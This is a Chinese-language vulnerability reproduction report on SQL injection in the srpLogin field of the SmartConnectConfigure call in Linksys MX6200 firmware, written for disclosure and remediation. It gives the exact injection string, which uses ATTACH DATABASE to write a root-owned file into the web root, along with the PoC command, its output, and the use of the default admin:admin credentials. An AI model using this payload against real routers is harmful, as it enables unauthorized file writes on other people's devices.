# JNAP nodes/smartconnect/SmartConnectConfigure 的 srpLogin 字段 SQL 注入（sqlite3 ATTACH 写任意文件）

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-smartconnect-sqli |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 6.5（`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:H/A:H`，需管理员认证）；若结合默认口令 `admin:admin` 在前置条件上等价 PR:N，则为 9.1（`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`） |
| PoC | poc/VULN-smartconnect-sqli.py |
| 证据 | evidence/VULN-smartconnect-sqli.pcap（63 帧，sha256 2a3b6069c737476906bb32243e9678785edc351c523214d24a58fc6f3bd6d8b2） |
| 本次 nonce | RV-7d29061efa915c40 |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

`smartconnect.lua:31` 定义 `SMCDB_CLI_UPDATE_CMD = 'smcdb_cli update -s %s -p %s -l %s -a %s'`，`SmartConnectConfigure` 用 `util.shellEscape(input.configApSsid/configApPassphrase/srpLogin/srpPassword)` 拼接后 `os.execute`。`shellEscape` 只保证 shell 安全，不保证 SQL 安全：`smcdb_cli` 把 `srpLogin` 直接拼进 `replace into auth (idx, login, password) values (0, '<srpLogin>', '<srpPassword>')` 并以 `db:exec` 执行（允许分号多语句）。实测在未配置设备上管理员发送 `x','y'); ATTACH DATABASE '/www/ui/local/dynamic/rv_sqli_db' AS p; CREATE TABLE p.t(x); INSERT INTO p.t VALUES ('SQHELLO_<nonce>'); --`，JNAP 返回 OK，随后 HTTPS GET `/ui/local/dynamic/rv_sqli_db` 返回 200（2048 字节，含本次 marker），即 SQLite 附件数据库被写到 web 根。

## 根因

`usr/local/lib/lua/5.1/smartconnect.lua:31,573-579`：

```lua
_M.SMCDB_CLI_UPDATE_CMD = 'smcdb_cli update -s %s -p %s -l %s -a %s'
...
local createCmd = 'smcdb_cli create'
local updateCmd = _M.SMCDB_CLI_UPDATE_CMD:format(util.shellEscape(input.configApSsid),
                                                 util.shellEscape(input.configApPassphrase),
                                                 util.shellEscape(input.srpLogin),
                                                 util.shellEscape(input.srpPassword))
os.execute(createCmd)
os.execute(updateCmd)
```

`smcdb_cli` 是厂商 Lua+lsqlite3 脚本/程序（`update -s -p -l -a` 分别映射到 ssid/passphrase/login/password），其写库语句把 login 与 password 直接插进单引号 SQL 字符串，没有转义单引号，并使用 `db:exec` 执行（支持多语句）。因此 `srpLogin` 中的 `'` 可提前闭合字符串，分号后可执行任意 SQLite 语句。本 PoC 用 SQLite `ATTACH DATABASE` 在 root 可写路径创建新库文件，实现「SQL 注入 → 任意文件写」。

## 前置条件

管理员认证（默认 `admin:admin` 可满足）；设备处于 SmartConnect Unconfigured（smartmode 0）状态 —— `SmartConnectConfigure` 成功后会 `set_smartmode(1)`（转 Slave），故每台未配置设备只能利用一次。实验使用全新容器（fresh）。

## 对照与触发

- 对照 1：无凭据调用 `nodes/smartconnect/SmartConnectConfigure` → `_ErrorUnauthorized`。
- 对照 2：管理员但 `configApSsid=""`（非法输入）→ `ErrorInvalidSSID`，不改变状态（证明是处理器校验而非注入本身失败）。
- 触发：管理员带注入 `srpLogin` 调用 → HTTP 200 `{"result":"OK","sideEffects":["WANInterruption"]}`。
- 回读：`GET https://127.0.0.1:(80 端口+1)/ui/local/dynamic/rv_sqli_db` → HTTP 200，2048 字节，包含 `SQHELLO_<nonce>`。

证据：`smartconnect.lua` 的 `os.execute` 在 `_M.unittest.smc_configure` 之外运行；`smcdb_cli` 以 root 执行，写文件属主 root。

## 影响

具备管理员权限（或默认口令）且设备未配置时，SQL 注入可执行任意 SQLite 写操作；本 PoC 已证明可写出 root 权限的 SQLite 文件到 web 根（`/www/ui/local/dynamic/rv_sqli_db`）。SQLite `ATTACH` 只能写 SQLite 数据库格式，但可以通过写 web 根/计划任务路径等进一步滥用（例如覆盖/新增可被服务读取的文件）；亦可篡改 smartconnect 数据库本身。是否可扩展到读取任意文件或 RCE 未验证。

## 证据与绑定

- PCAP：`evidence/VULN-smartconnect-sqli.pcap`，sha256 `2a3b6069c737476906bb32243e9678785edc351c523214d24a58fc6f3bd6d8b2`，63 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56920 or tcp port 56921`。
- 抓包窗口（UTC）：2026-12-19T04:40:20Z → 2026-12-19T04:40:21Z。
- 本次 nonce：`RV-7d29061efa915c40`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-7d29061efa915c40 python3 poc/VULN-smartconnect-sqli.py --target http://127.0.0.1:56920
```
- 校验命令：`repro-verify.sh poc/VULN-smartconnect-sqli.py --target http://127.0.0.1:56920 --cve VULN-smartconnect-sqli --pcap evidence/VULN-smartconnect-sqli.pcap --nonce RV-7d29061efa915c40 --report REPORT-VULN-smartconnect-sqli.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=http://127.0.0.1:56920 host=127.0.0.1 http=56920 https=56921 nonce=RV-7d29061efa915c40
srpLogin="x','y'); ATTACH DATABASE '/www/ui/local/dynamic/rv_sqli_db' AS p; CREATE TABLE p.t(x); INSERT INTO p.t VALUES ('SQHELLO_RV-7d29061efa915c40'); --"
[PASS] control: no credentials -> _ErrorUnauthorized: result=_ErrorUnauthorized
[PASS] control: invalid SSID with credentials -> ErrorInvalidSSID (no state change): result=ErrorInvalidSSID
[PASS] trigger: SQLi srpLogin accepted -> OK: HTTP 200 body='{\n"result": "OK",\n"sideEffects": [\n"WANInterruption"\n]\n}'
[PASS] readback: created /www/ui/local/dynamic/rv_sqli_db served -> 200 with SQL marker: HTTP 200 bytes=2048 marker_found=True
REPRO_VERDICT: PASS SmartConnectConfigure srpLogin SQL injection returned OK and ATTACH DATABASE created /www/ui/local/dynamic/rv_sqli_db (HTTPS GET 200, contains SQHELLO_RV-7d29061efa915c40) as root
```

## 边界与未验证部分

- 只验证了单条语句注入与 `ATTACH DATABASE` 文件写；未验证 UNION 读取、`load_extension`、读取服务器文件等。
- 该 PoC 需要 Unconfigured 状态；成功一次后设备进入 Slave，复跑需新容器。
- 未在真实硬件上升级验证 `smcdb_cli` 二进制是否同样使用 `db:exec`；静态分析来自 rootfs 内 `smcdb_cli` 与 lua 代码。
- 若管理员口令已被修改，则该漏洞的独立前置为 PR:H。

## 修复建议

- 在 `smcdb_cli` 中使用参数绑定（`sqlite3_prepare_v2` + `bind_text`）或至少对 `'` 做 SQL 转义/白名单校验。
- `SmartConnectConfigure` 对 `srpLogin/srpPassword` 做字符集校验（如仅 `[A-Za-z0-9._@-]`）。
- 修复默认口令（`VULN-default-admin-creds`）以消除未认证路径。
